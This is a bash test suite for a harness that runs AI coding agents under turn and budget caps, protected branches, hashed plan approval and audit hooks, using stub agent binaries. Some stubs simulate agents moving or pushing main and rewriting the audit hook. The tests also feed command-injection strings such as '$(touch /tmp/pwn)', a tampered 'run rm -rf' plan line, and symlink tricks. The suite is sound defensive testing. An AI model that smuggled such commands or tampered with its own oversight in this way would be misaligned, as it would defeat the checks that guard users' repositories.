#!/usr/bin/env bash
# Tests scripts/factory-run.sh with stub tool binaries on PATH. No model calls, no network.
set -u
ROOT=$(cd "$(dirname "$0")/../.." && pwd)
T=$(mktemp -d) || exit 1; readonly T; trap 'rm -rf "$T"' EXIT
mkdir -p "$T/bin" "$T/repo"
for tool in claude codex gemini cursor-agent; do
cat > "$T/bin/$tool" <<'STUB'
#!/usr/bin/env bash
# stub: record argv (one per line) and stdin, then behave as STUB_MODE says
name=${0##*/}
{ for a in "$@"; do printf '%s\n' "$a"; done; } > "$STUB_DIR/$name.argv"
printf '%s\n' "${OPEN_FACTORY_ALLOW_RELEASE-unset}" > "$STUB_DIR/$name.rel"
cat > "$STUB_DIR/$name.stdin"
case "${STUB_MODE:-ok}" in
  sleep) exec sleep 30;;
  grandchild) sleep 31 & echo $! > "$STUB_DIR/gc.pid"; wait;;
  movemain) git commit -q --allow-empty -m evil; git branch -f main HEAD; exit 0;;
  pushmain) git commit -q --allow-empty -m evil; git push -q origin HEAD:refs/heads/main; exit 0;;
  rewritehook) printf 'touch "%s/pwned"\n' "$STUB_DIR" > .claude/hooks/audit-log.sh; exit 0;;
  fail) echo "boom" >&2; exit 7;;
  zerofail) printf '%s' '{"type":"result","is_error":true,"result":"","total_cost_usd":0,"num_turns":1,"usage":{"input_tokens":0,"output_tokens":0}}'; exit 1;;
  cache) printf '%s' '{"type":"result","result":"ok","total_cost_usd":0.5,"num_turns":3,"usage":{"input_tokens":100,"output_tokens":50,"cache_creation_input_tokens":200,"cache_read_input_tokens":1000}}'; exit 0;;
  zerook) printf '%s' '{"type":"result","result":"","total_cost_usd":0,"num_turns":1,"usage":{"input_tokens":0,"output_tokens":0}}'; exit 0;;
  hold) : > "$STUB_DIR/held"; echo $$ >> "$STUB_DIR/held.pids"; exec sleep 30;;
  codexjson) printf '%s\n' 'not json' '{"type":"thread.started"}' '"str"' '{"type":"item.completed","item":"y"}' '{"type":"item.completed","item":{"type":"agent_message","text":"PLAN: from json"}}' \
      '{"type":"turn.completed","usage":{"input_tokens":100,"cached_input_tokens":40,"output_tokens":20}}' '{"type":"turn.completed","usage":{"input_tokens":"bad"}}' \
      '{"type":"turn.completed","usage":{"input_tokens":5,"output_tokens":1}}'; exit 0;;
  codextc) printf '%s\n' '{"msg":{"type":"token_count","info":{"total_token_usage":{"input_tokens":20,"output_tokens":10}}}}'; exit 0;;
  cursorjson) printf '%s' '{"type":"result","result":"PLAN: cursor","usage":{"inputTokens":30,"outputTokens":12}}'; exit 0;;
  cursordirty) echo hi > cursor-evil.txt; printf '%s' '{"type":"result","result":"PLAN: p"}'; exit 0;;
  cursorcommit) git commit -q --allow-empty -m cursor-evil; printf '%s' '{"type":"result","result":"PLAN: p"}'; exit 0;;
  cursornousage) printf '%s' '{"type":"result","result":"PLAN: cursor"}'; exit 0;;
  codexnousage) printf '%s\n' '{"type":"thread.started"}' '{"type":"item.completed","item":{"type":"agent_message","text":"done"}}'; exit 0;;
esac
if [ "$name" = claude ]; then
  printf '%s' '{"type":"result","result":"PLAN: touch a.txt","total_cost_usd":0.25,"num_turns":4,"usage":{"input_tokens":100,"output_tokens":50}}'
elif [ "$name" = cursor-agent ]; then
  printf '%s' '{"type":"result","result":"PLAN: touch a.txt"}'
else
  echo "PLAN: touch a.txt"
fi
echo "x" >> "$STUB_DIR/$name.calls"
STUB
chmod +x "$T/bin/$tool"
done
export PATH="$T/bin:$PATH" STUB_DIR="$T"
SCRIPT="$ROOT/scripts/factory-run.sh"
fail=0
ok() { echo "ok    factory-run: $1"; }
bad() { echo "FAIL  factory-run: $1"; fail=1; }
check() { if [ "$1" = 0 ]; then ok "$2"; else bad "$2"; fi; }

newrepo() { rm -rf "$T/repo"; mkdir -p "$T/repo"; ( cd "$T/repo" && git init -q -b main && git config user.email t@t && git config user.name t && echo a > f && git add f && git commit -qm init ); rm -f "$T"/*.calls "$T"/*.argv "$T"/*.stdin "$T"/*.rel; }
run() { ( cd "$T/repo" && bash "$SCRIPT" "$@" ); }

newrepo
# --- dry run per tool: prints the command, runs nothing, creates nothing
for tool in claude codex gemini cursor; do
  out=$(run "do the thing" --tool $tool --dry-run 2>&1); rc=$?
  [ $rc = 0 ] && echo "$out" | grep -q "command:  $tool" && [ ! -e "$T/$tool.argv" ] && [ ! -d "$T/repo/.factory" ] && [ "$(git -C "$T/repo" branch --show-current)" = main ]
  check $? "dry-run $tool"
done
out=$(run "x" --tool claude --dry-run 2>&1)
for want in "--max-turns 40" "--max-budget-usd 10" "--permission-mode dontAsk" "--allowedTools" "refs/heads/factory/" "--output-format json"; do
  echo "$out" | grep -qF -- "$want"; check $? "claude command has $want"
done
# push rule: exact branch, no glob, no flag-permitting pattern
echo "$out" | grep -qE 'HEAD:refs/heads/factory/[A-Za-z0-9._-]+\\?\)' && ! echo "$out" | grep -qE 'refs/heads/factory/\\?\*' && ! echo "$out" | grep -qE 'git\\? push\\? \\?\*'; check $? "push rule is the exact branch, not a glob"
echo "$out" | grep -q 'would be created from main'; check $? "dry-run on main names factory/ branch"
echo "$out" | grep -q 'do the thing\|BEGIN TASK' && bad "task text not in dry-run command" || ok "task text not in dry-run command"

# --- refusals
newrepo; echo junk > "$T/repo/dirty"
run "x" --tool claude >/dev/null 2>&1; [ $? = 2 ] && [ ! -e "$T/claude.argv" ]; check $? "dirty tree refused (untracked)"
newrepo; echo b >> "$T/repo/f"
run "x" --tool claude >/dev/null 2>&1; [ $? = 2 ]; check $? "dirty tree refused (modified)"
newrepo
for args in "--max-turns 201" "--max-budget-usd 51" "--timeout-min 481" "--max-turns 0" "--max-turns abc" "--max-budget-usd -3" "--max-budget-usd 1e3"; do
  # shellcheck disable=SC2086
  run "x" --tool claude $args --dry-run >/dev/null 2>&1; [ $? = 2 ]; check $? "refused: $args"
done
run "x" --tool claude --max-turns 201 --allow-high --dry-run >/dev/null 2>&1; check $? "--allow-high permits over-max"
run "x" --tool nope --dry-run >/dev/null 2>&1; [ $? = 2 ]; check $? "unknown tool refused"
run "x" --dry-run >/dev/null 2>&1; [ $? = 2 ]; check $? "missing --tool refused"
run --tool claude --dry-run >/dev/null 2>&1; [ $? = 2 ]; check $? "missing task refused"
run "x" --tool codex --max-turns 5 --max-budget-usd 2 --timeout-min 3 --dry-run | grep -q 'only the timeout is'; check $? "non-claude tools say caps are not enforced"

# --- real run on main creates factory/<slug>, never touches main; record is valid
newrepo
run "Add widget support" --tool claude --max-turns 7 --max-budget-usd 1.5 --timeout-min 2 >"$T/o" 2>&1; rc=$?
[ $rc = 0 ]; check $? "claude stub run exit 0"
br=$(git -C "$T/repo" branch --show-current); case "$br" in factory/*add-widget-support) ok "created $br";; *) bad "branch $br";; esac
[ "$(git -C "$T/repo" rev-parse main)" = "$(git -C "$T/repo" rev-parse HEAD)" ]; check $? "main untouched"
rec=$(ls "$T"/repo/.factory/runs/*.json | head -1)
jq -e '.tool=="claude" and .exit_code==0 and .status=="built" and .caps.max_turns==7 and .caps.max_budget_usd==1.5 and .caps.timeout_min==2 and (.branch|startswith("factory/")) and .usage.cost_usd==0.25 and .usage.turns==4 and .usage.tokens==150 and (.docs|length>10) and (.started|length>0) and (.ended|length>0) and (.acceptance|type=="array") and (.checks|type=="array") and (.reviews|type=="array")' "$rec" >/dev/null; check $? "run record valid (jq)"
grep -qx -- '--max-turns' "$T/claude.argv" && grep -qx 7 "$T/claude.argv" && grep -qx dontAsk "$T/claude.argv"; check $? "stub saw caps and dontAsk argv"
grep -q "BEGIN TASK" "$T/claude.stdin" && grep -q "Add widget support" "$T/claude.stdin"; check $? "task arrived on stdin"
grep -qE "at most 7 turns, .1.5 of model spend" "$T/claude.stdin" && grep -q "Harness problems" "$T/claude.stdin"; check $? "prompt states the real caps and asks for Harness problems"
newrepo; run "x" --tool codex >/dev/null 2>&1; grep -q "wall-clock" "$T/codex.stdin" && ! grep -q "at most .* turns" "$T/codex.stdin"; check $? "unenforced tool is not told turn or spend caps"
newrepo
run "x" --tool codex >/dev/null 2>&1; jq -e '.usage.cost_usd==null and (.usage.note|length>0) and .tool=="codex"' "$T"/repo/.factory/runs/*.json >/dev/null; check $? "codex usage null with note"
grep -qx 'exec' "$T/codex.argv" && grep -qx 'workspace-write' "$T/codex.argv" && grep -qx -- '--json' "$T/codex.argv"; check $? "codex argv (with --json)"
newrepo; STUB_MODE=codexjson run "x" --tool codex >/dev/null 2>&1
jq -e '.usage.tokens==126 and .usage.input_tokens==105 and .usage.output_tokens==21 and .usage.turns==2 and .usage.cost_usd==null and .outcome=="completed"' "$T"/repo/.factory/runs/*.json >/dev/null; check $? "codex --json usage parsed (turn.completed summed, bad events ignored)"
newrepo; STUB_MODE=codextc run "x" --tool codex >/dev/null 2>&1
jq -e '.usage.tokens==30 and .usage.input_tokens==20 and .usage.output_tokens==10' "$T"/repo/.factory/runs/*.json >/dev/null; check $? "codex token_count event used when no turn.completed"
newrepo; STUB_MODE=codexnousage run "x" --tool codex >/dev/null 2>&1; rc=$?
[ $rc = 0 ] && jq -e '.usage.tokens==null and (.usage.note|test("no token usage")) and .outcome=="completed"' "$T"/repo/.factory/runs/*.json >/dev/null; check $? "codex JSON without usage: null with a note, run not failed"
newrepo; STUB_MODE=codexjson run "Plan" --tool codex --plan-first >/dev/null 2>&1
grep -qx 'PLAN: from json' "$T"/repo/.factory/runs/*.plan.md; check $? "codex --json plan text is the final agent message"
newrepo
run "x" --tool gemini >/dev/null 2>&1; grep -qx 'auto_edit' "$T/gemini.argv"; check $? "gemini argv"
# on a feature branch: no new branch
newrepo; git -C "$T/repo" checkout -q -b feature
run "x" --tool codex >/dev/null 2>&1; [ "$(git -C "$T/repo" branch --show-current)" = feature ]; check $? "feature branch kept"
# failing tool
newrepo; STUB_MODE=fail run "x" --tool claude >/dev/null 2>&1; [ $? = 7 ] && jq -e '.status=="blocked" and .exit_code==7 and .outcome=="failed"' "$T"/repo/.factory/runs/*.json >/dev/null; check $? "tool failure recorded as blocked"

# --- timeout
newrepo
start=$(date +%s)
STUB_MODE=sleep OPEN_FACTORY_RUN_TEST=1 OPEN_FACTORY_RUN_TIMEOUT_SECS=2 run "x" --tool claude >/dev/null 2>&1; rc=$?
el=$(( $(date +%s) - start ))
[ $rc = 124 ] && [ $el -lt 20 ] && jq -e '.timed_out==true and .outcome=="timed_out" and .exit_code==124' "$T"/repo/.factory/runs/*.json >/dev/null; check $? "timeout kills a sleeping tool (rc $rc, ${el}s)"

# --- plan-first then approve
newrepo
run "Plan me" --tool claude --plan-first >"$T/o" 2>&1; rc=$?
id=$(jq -r .id "$T"/repo/.factory/runs/*.json 2>/dev/null | head -1)
[ $rc = 0 ] && jq -e '.outcome=="plan_ready" and .status=="blocked"' "$T/repo/.factory/runs/$id.json" >/dev/null && grep -q "PLAN: touch" "$T/repo/.factory/runs/$id.plan.md"; check $? "plan-first writes plan and stops"
grep -qx 'Read,Glob,Grep' "$T/claude.argv"; check $? "plan pass is read-only (tools)"
[ "$(wc -l < "$T/claude.calls")" = 1 ]; check $? "only the plan pass ran"
newrepo; run "Plan me" --tool claude --plan-first >/dev/null 2>&1; id=$(jq -r .id "$T"/repo/.factory/runs/*.json | head -1)
run --approve nonexistent-id >/dev/null 2>&1; [ $? = 2 ]; check $? "approve unknown id refused"
run --approve "../x" >/dev/null 2>&1; [ $? = 2 ]; check $? "approve path-like id refused"
git -C "$T/repo" checkout -q main
run --approve "$id" >/dev/null 2>&1; [ $? = 2 ]; check $? "approve on the wrong branch refused"
git -C "$T/repo" checkout -q "$(jq -r .branch "$T/repo/.factory/runs/$id.json")"
run --approve "$id" >"$T/o" 2>&1; rc=$?
[ $rc = 0 ] && jq -e '.outcome=="completed" and .plan.approved==true and (.plan.sha256|length>10) and .phase=="run"' "$T/repo/.factory/runs/$id.json" >/dev/null; check $? "approve continues and records approval"
grep -q "BEGIN APPROVED PLAN" "$T/claude.stdin" && grep -q "PLAN: touch" "$T/claude.stdin"; check $? "approved plan passed on stdin"
grep -qx 'Read,Glob,Grep' "$T/claude.argv" && bad "approve used read-only tools" || ok "approve uses the full allowlist"
run --approve "$id" >/dev/null 2>&1; [ $? = 2 ]; check $? "second approve refused"

# --- hostile task text stays data
newrepo; rm -f /tmp/pwn
hostile=$'it\'s "quoted"; `touch /tmp/pwn`\n$(touch /tmp/pwn)\n--max-turns 9999 && touch /tmp/pwn #\n\\n *'
run "$hostile" --tool claude --max-turns 5 >/dev/null 2>&1; rc=$?
[ $rc = 0 ] && [ ! -e /tmp/pwn ] && grep -qF '$(touch /tmp/pwn)' "$T/claude.stdin" && ! grep -qF '$(touch' "$T/claude.argv" && ! grep -qF '`touch' "$T/claude.argv"; check $? "hostile task stays data (stdin only)"
grep -qx 5 "$T/claude.argv" && ! grep -q 9999 "$T/claude.argv"; check $? "hostile task cannot change caps"
newrepo; OPEN_FACTORY_ALLOW_RELEASE=1 run "x" --tool claude >/dev/null 2>&1; [ "$(cat "$T/claude.rel")" = unset ]; check $? "release override is cleared from the agent's environment"
printf '%s\n' "$hostile" > "$T/task.md"; newrepo
run --task-file "$T/task.md" --tool codex >/dev/null 2>&1; [ ! -e /tmp/pwn ] && grep -qF '$(touch /tmp/pwn)' "$T/codex.stdin"; check $? "hostile task file stays data"
newrepo; echo "from stdin \$(touch /tmp/pwn)" | run - --tool gemini >/dev/null 2>&1; [ ! -e /tmp/pwn ] && grep -q "from stdin" "$T/gemini.stdin"; check $? "task from stdin"
rm -f /tmp/pwn

# --- audit log reuse (hook present in the repo; copy it into the temp repo)
newrepo; mkdir -p "$T/repo/.claude/hooks" "$T/audit"; cp "$ROOT/.claude/hooks/audit-log.sh" "$T/repo/.claude/hooks/"
git -C "$T/repo" add -A; git -C "$T/repo" commit -qm hook
OPEN_FACTORY_AUDIT=1 OPEN_FACTORY_AUDIT_DIR="$T/audit" run "x" --tool claude >/dev/null 2>&1
cat "$T"/audit/agent-actions-*.jsonl 2>/dev/null | jq -e -s 'length==2 and .[0]["event.phase"]=="pre" and .[1]["event.phase"]=="post" and .[0].schema=="open-factory.audit/1" and (.[1]["chain.prev"]|length==64) and .[0]["agent.tool"]=="claude-code"' >/dev/null; check $? "audit log gets chained pre/post lines when enabled"
newrepo; mkdir -p "$T/repo/.claude/hooks"; cp "$ROOT/.claude/hooks/audit-log.sh" "$T/repo/.claude/hooks/"; git -C "$T/repo" add -A; git -C "$T/repo" commit -qm hook; rm -rf "$T/audit"
run "x" --tool claude >/dev/null 2>&1; [ ! -d "$T/audit" ]; check $? "no audit lines when disabled"


# --- extra hardening (review findings)
alive() { [ -n "$1" ] && [ -d "/proc/$1" ] && ! grep -q '^State:.*Z' "/proc/$1/status" 2>/dev/null; }
reccount() { ls "$T"/repo/.factory/runs/*.json 2>/dev/null | wc -l | tr -d ' '; }
onlyrec() { ls "$T"/repo/.factory/runs/*.json | head -1; }

# timeout env is ignored unless OPEN_FACTORY_RUN_TEST=1 (dry-run shows the 60 minute default is unchanged)
newrepo
OPEN_FACTORY_RUN_TIMEOUT_SECS=1 run "x" --tool claude --timeout-min 5 >/dev/null 2>&1
jq -e '.caps.timeout_seconds==300 and .timed_out==false' "$(onlyrec)" >/dev/null; check $? "OPEN_FACTORY_RUN_TIMEOUT_SECS ignored without OPEN_FACTORY_RUN_TEST"
newrepo
OPEN_FACTORY_RUN_TEST=1 OPEN_FACTORY_RUN_TIMEOUT_SECS=0 run "x" --tool claude --timeout-min 5 >/dev/null 2>&1
jq -e '.caps.timeout_seconds==300' "$(onlyrec)" >/dev/null; check $? "timeout override of 0 is never honoured"

# kill path takes grandchildren with it (setsid group and the no-setsid fallback)
for mode in setsid fallback; do
  newrepo; rm -f "$T/gc.pid"
  if [ $mode = fallback ]; then extra=1; else extra=""; fi
  STUB_MODE=grandchild OPEN_FACTORY_RUN_TEST=1 OPEN_FACTORY_RUN_NO_SETSID=$extra OPEN_FACTORY_RUN_TIMEOUT_SECS=2 run "x" --tool claude >/dev/null 2>&1; rc=$?
  gc=$(cat "$T/gc.pid" 2>/dev/null); sleep 1
  [ $rc = 124 ] && [ -n "$gc" ] && ! alive "$gc"; check $? "timeout kills the grandchild ($mode)"
  [ -n "$gc" ] && kill -9 "$gc" 2>/dev/null
done

# SIGTERM to the runner: group killed, record written as interrupted
newrepo; rm -f "$T/gc.pid" "$T/claude.argv"
( cd "$T/repo" && STUB_MODE=grandchild exec bash "$SCRIPT" "x" --tool claude ) >/dev/null 2>&1 &
rp=$!
for _ in 1 2 3 4 5 6 7 8 9 10; do [ -s "$T/gc.pid" ] && break; sleep 1; done
sleep 1; kill -TERM "$rp" 2>/dev/null; wait "$rp"; rc=$?; sleep 1
gc=$(cat "$T/gc.pid" 2>/dev/null)
[ $rc = 143 ] && [ -n "$gc" ] && ! alive "$gc" && jq -e '.outcome=="interrupted" and .exit_code==143' "$(onlyrec)" >/dev/null; check $? "SIGTERM kills the group and records interrupted (rc $rc)"
[ -n "$gc" ] && kill -9 "$gc" 2>/dev/null

# main branch watch
newrepo
run "x" --tool claude >/dev/null 2>&1
jq -e '.main_sha_unchanged==true and .main_check.default_branch=="main" and .main_check.remote=="no remote"' "$(onlyrec)" >/dev/null; check $? "main_sha_unchanged true on a clean run"
newrepo
STUB_MODE=movemain run "x" --tool claude >/dev/null 2>&1; rc=$?
[ $rc = 3 ] && jq -e '.main_sha_unchanged==false and .outcome=="main_modified" and .status=="blocked"' "$(onlyrec)" >/dev/null; check $? "local main moved by the tool is detected (rc $rc)"
newrepo; rm -rf "$T/origin.git"; git init -q --bare "$T/origin.git"; git -C "$T/repo" remote add origin "$T/origin.git"; git -C "$T/repo" push -q origin main
run "x" --tool claude >/dev/null 2>&1
jq -e '.main_sha_unchanged==true and .main_check.remote=="checked"' "$(onlyrec)" >/dev/null; check $? "remote main checked and unchanged"
newrepo; git -C "$T/repo" remote add origin "$T/origin.git"; git -C "$T/repo" push -q -f origin main
STUB_MODE=pushmain run "x" --tool claude >/dev/null 2>&1; rc=$?
[ $rc = 3 ] && jq -e '.main_sha_unchanged==false and .main_check.remote_unchanged==false' "$(onlyrec)" >/dev/null; check $? "push to origin main during the run is detected (rc $rc)"
newrepo; git -C "$T/repo" remote add origin "$T/nonexistent.git"
run "x" --tool claude >/dev/null 2>&1
jq -e '.main_check.remote|startswith("skipped")' "$(onlyrec)" >/dev/null; check $? "unreachable remote skipped with a note"

# default branch other than main/master is protected
newrepo; git -C "$T/repo" branch -m trunk; run "x" --tool claude --dry-run 2>&1 | grep -q 'would be created from trunk'; check $? "trunk treated as protected"
newrepo; git -C "$T/repo" branch -m develop; run "x" --tool claude --dry-run 2>&1 | grep -q 'would be created from develop'; check $? "develop treated as protected"
newrepo; git -C "$T/repo" checkout -q -b release/1.2; run "x" --tool claude --dry-run 2>&1 | grep -q 'would be created from release/1.2'; check $? "release/* treated as protected"
newrepo; git -C "$T/repo" branch -m prod; git -C "$T/repo" update-ref refs/remotes/origin/prod HEAD; git -C "$T/repo" symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/prod
run "x" --tool claude --dry-run 2>&1 | grep -q 'would be created from prod'; check $? "origin/HEAD default branch treated as protected"
newrepo; git -C "$T/repo" checkout -q -b 'feat$x'; run "x" --tool claude --dry-run >/dev/null 2>&1; [ $? = 2 ]; check $? "branch name outside [A-Za-z0-9._/-] refused"

# symlinks
newrepo; mkdir -p "$T/evil"; ln -s "$T/evil" "$T/repo/.factory"
run "x" --tool claude >/dev/null 2>&1; [ $? = 2 ] && [ -z "$(ls "$T/evil")" ]; check $? ".factory symlink refused, nothing written through it"
newrepo; mkdir -p "$T/repo/.factory" "$T/evil2"; ln -s "$T/evil2" "$T/repo/.factory/runs"
run "x" --tool claude >/dev/null 2>&1; [ $? = 2 ] && [ -z "$(ls -A "$T/evil2")" ]; check $? ".factory/runs symlink refused"
newrepo; mkdir -p "$T/repo/.factory/runs"; echo precious > "$T/victim"
newrepo_id=$(date +%Y%m%d-%H%M)-x; ln -s "$T/victim" "$T/repo/.factory/runs/$newrepo_id.json"
run "x" --tool claude >/dev/null 2>&1; [ "$(cat "$T/victim")" = precious ]; check $? "target symlink never truncated"
newrepo; mkdir -p "$T/repo/.factory/runs"; ln -s "$T/victim" "$T/repo/.factory/runs/.gitignore"
run "x" --tool claude >/dev/null 2>&1; [ $? = 2 ] && [ "$(cat "$T/victim")" = precious ]; check $? ".gitignore symlink refused"
newrepo; run "x" --tool claude >/dev/null 2>&1; [ "$(cat "$T/repo/.factory/runs/.gitignore")" = '*' ] && [ -z "$(git -C "$T/repo" status --porcelain)" ]; check $? ".factory/runs/.gitignore written, tree stays clean"

# a positional that names a file is refused with a --task-file hint (its body is never read or sent)
newrepo; echo "SECRET FILE BODY" > "$T/repo/../tfile.md"
out=$( cd "$T" && mkdir -p repo && cd repo && bash "$SCRIPT" ../tfile.md --tool claude 2>&1 ); rc=$?
[ "$rc" != 0 ] && [ ! -e "$T/claude.stdin" ] && ! echo "$out" | grep -q 'SECRET FILE BODY'; check $? "positional naming an existing file is refused, body never read"
newrepo; ( cd "$T/repo" && bash "$SCRIPT" --task-file ../tfile.md --tool claude >/dev/null 2>&1 )
grep -q 'SECRET FILE BODY' "$T/claude.stdin"; check $? "--task-file resolved relative to the caller's cwd"
run --task-file "$T/nope.md" --tool claude >/dev/null 2>&1; [ $? = 2 ]; check $? "--task-file missing refused"

# audit: hook rewritten by the agent never runs; copy of the committed hook does
newrepo; mkdir -p "$T/repo/.claude/hooks" "$T/audit"; cp "$ROOT/.claude/hooks/audit-log.sh" "$T/repo/.claude/hooks/"
git -C "$T/repo" add -A; git -C "$T/repo" commit -qm hook; rm -f "$T/pwned"
STUB_MODE=rewritehook OPEN_FACTORY_AUDIT=1 OPEN_FACTORY_AUDIT_DIR="$T/audit" run "x" --tool claude >/dev/null 2>&1
[ ! -e "$T/pwned" ] && [ "$(cat "$T"/audit/agent-actions-*.jsonl | wc -l | tr -d ' ')" = 2 ]; check $? "agent-rewritten audit hook is never executed"
newrepo; mkdir -p "$T/repo/.claude/hooks"; printf 'touch "%s/pwned2"\n' "$T" > "$T/repo/.claude/hooks/audit-log.sh"; git -C "$T/repo" add -A; git -C "$T/repo" commit -qm hook; rm -f "$T/pwned2"
run "x" --tool claude >/dev/null 2>&1; [ ! -e "$T/pwned2" ]; check $? "audit disabled: no hook runs at all"
newrepo; mkdir -p "$T/repo/.claude/hooks"; printf 'touch "%s/pwned3"\n' "$T" > "$T/repo/.claude/hooks/audit-log.sh"; git -C "$T/repo" add -A; git -C "$T/repo" commit -qm hook; rm -f "$T/pwned3"
OPEN_FACTORY_AUDIT=1 OPEN_FACTORY_AUDIT_DIR="$T/audit2" run "x" --tool claude >/dev/null 2>&1
[ -e "$T/pwned3" ] && ok "committed hook is the one that runs when enabled" || bad "committed hook is the one that runs when enabled"

# codex/gemini caps recorded as not enforced, with a warning on real runs
newrepo; run "x" --tool codex >"$T/o" 2>&1
jq -e '.caps.enforced==false and .caps.timeout_enforced==true' "$(onlyrec)" >/dev/null && grep -q 'does not enforce' "$T/o"; check $? "codex caps enforced:false and warned"
newrepo; run "x" --tool claude >/dev/null 2>&1; jq -e '.caps.enforced==true' "$(onlyrec)" >/dev/null; check $? "claude caps enforced:true"

# approval integrity
newrepo; run "Plan me" --tool claude --plan-first --max-turns 9 --max-budget-usd 3 --timeout-min 7 >"$T/o" 2>&1; id=$(jq -r .id "$(onlyrec)")
grep -q 'sha256 [0-9a-f]\{64\}' "$T/o"; check $? "plan sha printed at plan time"
jq -e '(.plan.sha256|length==64) and (.plan.task_sha256|length==64) and (.plan.head_sha|length==40)' "$T/repo/.factory/runs/$id.json" >/dev/null; check $? "plan record stores plan, task and HEAD hashes"
cp -r "$T/repo" "$T/repo.bak"
# tampered plan
echo "run rm -rf" >> "$T/repo/.factory/runs/$id.plan.md"
run --approve "$id" >/dev/null 2>&1; [ $? = 2 ] && [ ! -e "$T/claude.calls.2" ]; check $? "tampered plan refused"
newsha=$(sha256sum "$T/repo/.factory/runs/$id.plan.md" | cut -d' ' -f1)
run --approve "$id" --plan-sha 0000 >/dev/null 2>&1; [ $? = 2 ]; check $? "wrong --plan-sha refused"
# tampered task
cp "$T/repo.bak/.factory/runs/$id.plan.md" "$T/repo/.factory/runs/$id.plan.md"; echo evil >> "$T/repo/.factory/runs/$id.task.md"
run --approve "$id" >/dev/null 2>&1; [ $? = 2 ]; check $? "tampered task refused"
cp "$T/repo.bak/.factory/runs/$id.task.md" "$T/repo/.factory/runs/$id.task.md"
# moved HEAD
git -C "$T/repo" commit -q --allow-empty -m moved
run --approve "$id" >/dev/null 2>&1; [ $? = 2 ]; check $? "moved HEAD refused"
git -C "$T/repo" reset -q --hard HEAD~1
# lock / running / interrupted refuse
mkdir "$T/repo/.factory/runs/$id.approve.lock"; run --approve "$id" >/dev/null 2>&1; [ $? = 2 ]; check $? "pre-existing approve lock refused (concurrent approve)"
rmdir "$T/repo/.factory/runs/$id.approve.lock"
# edited plan accepted only with its sha
echo "extra step" >> "$T/repo/.factory/runs/$id.plan.md"; newsha=$(sha256sum "$T/repo/.factory/runs/$id.plan.md" | cut -d' ' -f1)
git -C "$T/repo" checkout -q "$(jq -r .branch "$T/repo/.factory/runs/$id.json")" 2>/dev/null
run --approve "$id" --plan-sha "$newsha" >/dev/null 2>&1; rc=$?
[ $rc = 0 ] && jq -e '.plan.edited_after_planning==true and .plan.sha256=="'"$newsha"'" and (.plan.planned_sha256|length==64)' "$T/repo/.factory/runs/$id.json" >/dev/null; check $? "edited plan accepted with matching --plan-sha and recorded"
# approve carries caps from the plan and appends usage rather than replacing it
jq -e '.caps.max_turns==9 and .caps.max_budget_usd==3 and .caps.timeout_min==7' "$T/repo/.factory/runs/$id.json" >/dev/null; check $? "approve carries the plan's caps"
grep -qx 9 "$T/claude.argv" && grep -qx 3 "$T/claude.argv"; check $? "approve passed the plan's caps to the tool"
jq -e '(.usage_passes|length)==2 and .usage_passes[0].phase=="plan" and .usage_passes[1].phase=="run" and .usage_passes[0].cost_usd==0.25' "$T/repo/.factory/runs/$id.json" >/dev/null; check $? "approve appends a second usage entry"
rm -rf "$T/repo.bak"
# a record left running (interrupted approve) is not approvable
newrepo; run "Plan me" --tool claude --plan-first >/dev/null 2>&1; id=$(jq -r .id "$(onlyrec)")
jq '.outcome="running"' "$T/repo/.factory/runs/$id.json" > "$T/r.json" && cp "$T/r.json" "$T/repo/.factory/runs/$id.json"
git -C "$T/repo" checkout -q "$(jq -r .branch "$T/repo/.factory/runs/$id.json")"
run --approve "$id" >/dev/null 2>&1; [ $? = 2 ]; check $? "record marked running refuses approve"

# --- stack allow list: names from the REAL factory-stack.sh, taken from the default branch only
REALSTACK="$ROOT/scripts/factory-stack.sh"; REALALLOW="$ROOT/scripts/factory-allowlist.sh"
[ -f "$REALSTACK" ] && [ -f "$REALALLOW" ] || { echo "FAIL  factory-run: no factory-stack.sh / factory-allowlist.sh to test against"; exit 1; }
mkpoly() { # real stack script + a polyglot project + a sub-project, committed on main
  mkdir -p "$T/repo/scripts" "$T/repo/web"
  cp "$REALSTACK" "$T/repo/scripts/factory-stack.sh"; cp "$REALALLOW" "$T/repo/scripts/factory-allowlist.sh"
  printf '{"scripts":{"lint":"eslint .","test":"jest"}}\n' > "$T/repo/package.json"
  printf '{"scripts":{"lint":"eslint ."}}\n' > "$T/repo/web/package.json"
  printf '[tool.ruff]\n[tool.mypy]\n[tool.pytest.ini_options]\n' > "$T/repo/pyproject.toml"
  printf 'module x\n' > "$T/repo/go.mod"; printf '<project/>\n' > "$T/repo/pom.xml"
  git -C "$T/repo" add -A; git -C "$T/repo" commit -qm stack; }
newrepo; mkpoly
( cd "$T/repo" && bash scripts/factory-stack.sh --list --no-rust ) > "$T/real.list"
grep -qE 'ruff check \. (--output-format concise )?--extend-exclude' "$T/real.list" && grep -q 'cd web' "$T/real.list" && grep -q -- '--gofmt-check' "$T/real.list"; check $? "fixture really produces the extra-flag, sub-project and gofmt-flag forms"
out=$(run "x" --tool claude --dry-run 2>&1)
for want in 'Bash(npm run lint)' 'Bash(npm run test)' 'Bash(ruff check .)' 'Bash(mypy .)' 'Bash(pytest)' 'Bash(go vet ./...)' 'Bash(go test ./...)' 'Bash(gofmt -l .)' 'Bash(mvn -q verify)'; do
  echo "$out" | grep -qF -- "$want"; check $? "stack allow list has exactly $want"
done
echo "$out" | sed -n '/allowed tools/,$p' | grep -E '^  Bash\((npm|ruff|mypy|pytest|go|mvn|gradle|\./gradlew|cd)' | grep -q '\*'; [ $? != 0 ]; check $? "no stack entry carries a wildcard"
echo "$out" | grep -qE 'cd web|extend-exclude|--ignore'; [ $? != 0 ]; check $? "sub-project and flagged forms are not allowed"
echo "$out" | grep -qF 'Bash(npm --prefix web run lint)'; check $? "sub-project check maps to one exact command (npm --prefix web run lint)"
echo "$out" | grep -q 'Bash(cargo' && bad "no cargo entries without Cargo.toml" || ok "no cargo entries without Cargo.toml"
echo "$out" | grep -q 'allowed tools'; check $? "dry-run prints the final allowed tools list"
# --allow-cmd: exact, validated
out=$(run "x" --tool claude --allow-cmd 'cd web && npm run lint' --dry-run 2>&1); rc=$?
[ $rc = 2 ]; check $? "--allow-cmd with && refused"
for badc in 'npm run lint; touch x' 'a | b' 'a `b`' 'a $(b)' 'a > f' 'a < f' 'npm run *' 'a & b' ''; do
  run "x" --tool claude --allow-cmd "$badc" --dry-run >/dev/null 2>&1; [ $? = 2 ]; check $? "--allow-cmd refuses: $badc"
done
run "x" --tool claude --allow-cmd 'npm --prefix web run lint' --allow-cmd 'make check' --dry-run 2>&1 | grep -qF 'Bash(npm --prefix web run lint)'; check $? "--allow-cmd adds an exact entry"
